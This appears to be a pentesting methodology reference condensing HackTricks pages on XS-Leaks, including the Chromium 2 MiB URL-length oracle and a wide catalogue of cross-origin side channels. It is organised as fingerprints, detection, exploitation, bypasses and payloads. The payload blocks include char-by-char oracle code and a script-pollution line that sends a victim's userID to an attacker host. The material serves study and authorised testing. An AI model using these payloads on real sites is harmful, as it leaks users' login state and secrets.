## Related
- pentesting-web/xss-cross-site-scripting/dom-clobbering.md
- performance.now-+-force-heavy-task.md
- event-loop-blocking-+-lazy-images.md
- XS-Leaks Wiki Execution Timing
- pentesting-web/postmessage-vulnerabilities

---

<!-- card:url-max-length-client-side.md -->
### ▸ URL Max Length - Client Side (XS-Leak)
*source: `methodology/cards/vuln/url-max-length-client-side.md`*

# URL Max Length - Client Side (XS-Leak)

`pentesting-web/xs-search/url-max-length-client-side.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/url-max-length-client-side.md)

> A Chromium XS-Leak abusing the 2 MiB kMaxURLChars limit: a fragment-padded credentialed top-level navigation whose hit/miss paths differ in final URL length either commits cross-origin (origin read throws) or gets blocked to a readable about:blank, yielding a one-bit secret oracle.

## Fire when you see (fingerprints)
- Target is Chromium-based (behavior is Chromium-specific; kMaxURLChars = 2*1024*1024 = 2,097,152)
- A credentialed top-level GET whose hit vs miss produces final URLs of DIFFERENT length (state-dependent redirect/path/query growth)
- SameSite=Lax cookies that ride a top-level navigation
- Redirect Location has NO fragment of its own (so the attacker's inherited fragment padding survives)
- Search/lookup endpoints that reflect secret-dependent data into a redirect destination


## Detection
- Open window.open(base + candidate + '#' + 'A'.repeat(nearLimit)); poll w.origin
- SecurityError on w.origin => popup committed cross-origin (candidate = 'nope', eliminated)
- Readable origin that persists (beyond the pre-navigation initial doc) => oversized navigation was blocked => candidate possible hit (about:blank#blocked)
- Calibrate the boundary with known hit/miss queries in the exact Chromium build


## Exploitation
- Pad in the FRAGMENT (not sent over HTTP, so no server request-line limit); browser carries the original fragment into a redirect that lacks its own
- Size the padding so a hit's extra redirect growth pushes the final serialized URL just over 2 MiB while a miss stays under
- Retain the popup WindowProxy; use it as an elimination oracle across a charset, char by char
- Count the serialized/canonicalized URL length (percent-encoding changes size); ASCII fragment keeps it predictable


## Escalation
- Character-by-character extraction of a secret reflected into a length-changing redirect (e.g. flag/token prefix)


## Bypasses
- Fragment padding avoids crossing server/proxy request-line length limits since fragments aren't sent in the HTTP request
- SameSite=Lax cookies accompany the top-level nav even though they'd be absent on a cross-site subresource probe


## Payloads
```
function padBelowLimit(base, slack=1){const u=new URL(base);u.hash="";const head=u.href+"#";const count=2*1024*1024-head.length-slack;return head+"A".repeat(count);}
let w = window.open(curr + char + "#" + "A".repeat(2*1024*1024 - curr.length - 2))
try { w.origin } catch { fetch("/?nope="+char); return } // SecurityError = committed cross-origin
```


## Notes
- Elimination oracle: SecurityError => cross-origin commit (nope); readable survivors => possible hits
- Initial popup is readable BEFORE its navigation commits — never classify the first successful read as a hit; use a bounded polling deadline
- Multiple simultaneous 2 MiB URLs are memory-heavy and can destabilize a browser bot -> keep concurrency low, confirm survivors over runs
- Not generic: needs length-changing redirect + inherited fragment + usable popup + Chromium initial-doc-preserving behavior; a Location with its own fragment breaks it; measure Firefox/WebKit/WebView separately


## Related
- xs-search / XS-Leaks README (defenses)
- HackTM CTF 2023 secrets writeup

---

<!-- card:xs-search.md -->
### ▸ XS-Search / XS-Leaks
*source: `methodology/cards/vuln/xs-search.md`*

# XS-Search / XS-Leaks

`pentesting-web/xs-search/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xs-search/README.md)

> Cross-origin side-channel techniques that let an attacker site infer secret/authenticated state of a victim's session on another origin (login status, account ID, search hits, response size/status) by observing detectable differences via inclusion of the target as script/iframe/image/fetch/popup.

## Fire when you see (fingerprints)
- Authenticated search/query endpoint whose response (size, status code, redirect, frame count) differs based on a secret or on a hit vs miss
- Endpoint returns different Content-Type (HTML vs JSON) on match vs mismatch -> script-load CORB oracle
- Page served without X-Frame-Options/CSP frame-ancestors (framable) -> frame counting, onload, id-focus leaks
- Cookies without SameSite=Lax/Strict or set SameSite=None -> cross-site requests carry session
- Missing COOP / CORP / Cross-Origin-Resource-Policy headers
- Access-Control-Allow-Origin reflects Origin (not wildcard) -> cache-probing CORS-error oracle
- Resource loaded only for logged-in users (e.g. login-only script /signals/iwl.js)
- Identifiers encoded in subdomain labels (www.<username>.sb.example.com)
- Weak/variable-length ETag W/"<hex-size>-<hash>" (Express jshttp/etag, Apache, Nginx, Tomcat, H2O)
- Content-Disposition: attachment download endpoints gated by auth
- Widgets that postMessage to parent after load (e.g. facebook plugins/like.php __user=)
- Server-side redirect that reflects user input into the redirect target
- text/plain responses lacking X-Content-Type-Options: nosniff (content-sniffing)


## Detection
- Identify two distinguishable States of the target (e.g. logged-in vs out, search hit vs miss) and pick an Inclusion Method (HTML element, frame, popup, fetch) plus a Leak Technique
- Replay an authenticated sensitive request in Burp with/without Sec-Fetch-* headers (Sec-Fetch-Site: cross-site, Sec-Fetch-Mode: no-cors/navigate, varying Sec-Fetch-Dest) to find endpoints that answer 200 cross-site -> leakable
- Test whether target is framable (no XFO/CSP), whether COOP/CORP set, whether ACAO reflects Origin
- Probe response for differences in status code, body size, number of frames, redirects, headers, or timing between the two states
- Confirm any finding from a real cross-site page, since Burp replay only shows what the server accepts, not browser-enforced isolation
- Use XSinator (https://xsinator.com/) to test which XS-Leaks the victim browser is vulnerable to


## Exploitation
- Inclusion methods: HTML elements (script/img/link/object/audio/video via HTTPLeaks list), frames (iframe/object/embed + contentWindow if unframed), pop-ups (window.open window handle, bypasses framing/cookie limits), JavaScript requests (XHR/Fetch with redirect control)
- Event-handler oracles: onload/onerror status-code leak (also scriptless <object data=404><object data=//attacker/?error>); Content-Type/CORB script-load oracle (HTML=onload, JSON=CORB onerror) to brute-force identifiers; postMessage-vs-XFO-deny oracle to brute active account; JS-execution oracle (attacker JS runs only in negative case); #id+error+onload hash loop; onblur id/name leak via #id focus
- Timing techniques: performance.now()/implicit clocks; onload timing (+ forced heavy task); unload/beforeunload timing; sandboxed-frame timing (sandbox attr strips JS so network dominates); event-loop timing & busy-event-loop (bypasses Site Isolation); connection-pool exhaustion (lock 255/256 sockets, or 6-per-origin in Chrome)
- Global limits: WebSocket connection-limit exhaustion leaks count of target's WS connections; Payment Request API (only one active) detects active payment
- Performance API leaks: error / X-Frame-Options / CORP / download / empty-page / XSS-Auditor responses create no resource-timing entry; style-reload & request-merging bugs; redirectStart leak; negative duration on redirect; nextHopProtocol empty under CORP; cache detection; network duration
- Error-message leaks: MediaError.message distinguishes cross-origin status (Firefox); CORS error exposes full redirect URL (WebKit); SRI bogus-hash error reveals content length; CSP violation report leaks redirect target domain; cache-probing with error events; CSP directive probing via iframe csp attribute; CORP/CORB nosniff detection
- Readable attributes: Fetch redirect:manual response.type==opaqueredirect; COOP via opener/contentWindow; URL max length server-side (request length limit + cookie bomb) and client-side (Chrome 2MB -> about:blank#blocked, window.origin readable); max-redirects (19+1); history.length oracles (incl. same-URL guess and ETag-length 431 oracle); frame counting (window.length, PDF embed); HTMLElement leaks (media duration/dimensions, image height/width, video decoded bytes); content-sniffing (UTF-16 script, ICO image width byte); CSS property via getComputedStyle; CSS :visited history; ContentDocument XFO empty-doc; download detection (download bar height, iframe/window.open navigation); partitioned-cache bypass via *.example.com same cache key; fetch+AbortController cache probe/evict; script pollution (overwrite built-ins / Function.prototype.default + __esModule hooks to read module-scoped data); subdomain probing for login state
- HTML-only injection (no JS): dangling markup; image lazy-loading char-by-char (junk fill + loading=lazy, image loads only if injection before secret); scroll-to-text-fragment #:~:text=SECR oracle; lazy-loading time-based; ReDoS and CSS ReDoS via jQuery(location.hash) selector timing; CSS injection


## Escalation
- Boolean oracle -> brute-force secrets char-by-char (search queries, account IDs, usernames in subdomains, flags)
- Login-state oracle -> deanonymization / confirm a victim is authenticated to a target property
- Combine inclusion types (script/iframe/object) per candidate to amplify a single bit into reliable identity disclosure


## Bypasses
- Sandbox iframe attribute strips JS execution so timing reflects only network
- Event-loop/busy-loop timing bypasses Site Isolation (no direct cross-origin data access needed)
- Partitioned HTTP cache bypassed by including resource via *.example.com so cache key matches top-level navigation
- Double-parse / cookie-bomb to push responses over server header/length limits
- Fetch Metadata resource-isolation policy weaknesses: same-site trusted (sibling-subdomain XSS), navigation allowed for all methods incl POST, iframe/object/embed destinations allowed, exempt API/export/search paths, monitor-only mode never enforced
- CORS error cache-probe only works when Origin is reflected, not with ACAO: *


## Payloads
```
<object data="//example.com/404"><object data="//attacker.com/?error"></object></object>
fb.src=`https://www.facebook.com/plugins/like.php?__a=1&__user=${id}`; onmessage=()=>r(true) // active-account brute
<iframe src="example.html" sandbox></iframe> // network-only timing
win.location=url+'#aaa'; win.location='about:blank'; return win.history.length // same-URL history oracle
Function.prototype.default=(e)=>{if(typeof e.userID==='string')fetch('//attacker.test/?id='+e.userID)}; Function.prototype.__esModule=1 // script pollution module exfil
<img src=/something loading=lazy> + thousands of W junk // lazy-load char oracle
https://victim.com/post.html#:~:text=SECR // scroll-to-text-fragment oracle
$("*:has(*:has(*:has(*)) ...) main[id='site-main']") // CSS ReDoS timing via jQuery(location.hash)
Sec-Fetch-Site: cross-site / Sec-Fetch-Mode: no-cors / Sec-Fetch-Dest: script (fetch-metadata policy test)
```


## Tools
- XSinator (xsinator.com) + paper
- XS-Leaks Wiki (xsleaks.dev)
- HTTPLeaks (github.com/cure53/HTTPLeaks) inclusion-element list
- Burp (replay with varied Sec-Fetch-* headers)


## Notes
- Six primitive dimensions to reason about: Vulnerable Web, Attacker Web, Inclusion Method, Leak Technique, States, Detectable Differences
- Detectable-difference categories: Status Code, API Usage, Redirects, Page Content, HTTP Header, Timing
- XSinator deliberately excludes service-worker, app-specific-misconfig (CORS/postMessage/XSS) and time-based leaks
- CSS :visited leak does not work in headless Chrome
- Even a correct Fetch-Metadata policy allows top-level GET navigations, so window.open-based leaks still need COOP/SameSite/framing protections
- ETag-length 431 oracle (SECCON CTF 14) needs CSRF to change response size, variable-length ETag, server header-size limit, Chromium victim


## Diagrams to review (not in text)
- `../../images/image (769).png` — Manual Redirect (fetch) code example / diagram — the only inline content image. Prose only says 'it's possible to find out if a response to a fetch request is a redirect' but does NOT restate the actual JS/fetch code shown in the image; open it to read the exact Fetch-API manual-redirect detection snippet.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (769).png


## Related
- pentesting-web/dangling-markup-html-scriptless-injection/README.md (same-site leaks, dangling markup)
- pentesting-web/postmessage-vulnerabilities/README.md
- pentesting-web/csrf-cross-site-request-forgery.md (same-site sibling / fetch-metadata bypass)
- pentesting-web/xs-search/css-injection
- pentesting-web/regular-expression-denial-of-service-redos.md
- pentesting-web/iframe-traps.md



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- postMessage Broadcasts (raw §230): the card references postMessage only as an XFO-deny oracle and as a fingerprint, but omits the distinct technique that a widget/app broadcasting postMessage WITHOUT a restricted targetOrigin lets ANY attacker window directly read sensitive data, and that mere message presence/absence is itself a login-state/user-status oracle. Card should add a 'postMessage broadcast' leak bullet (listen for all postMessages; unrestricted targetOrigin = direct data read + auth oracle).
- Service Worker registration detection (raw §435): a resource cached by a target origin's service worker loads from SW cache when fetched via iframe, detectable via Performance API, revealing whether an SW is registered for an origin. Card only mentions service-worker in the context of XSinator exclusions, not as an active detection technique. Add a Performance-API bullet for SW-registration detection.

---

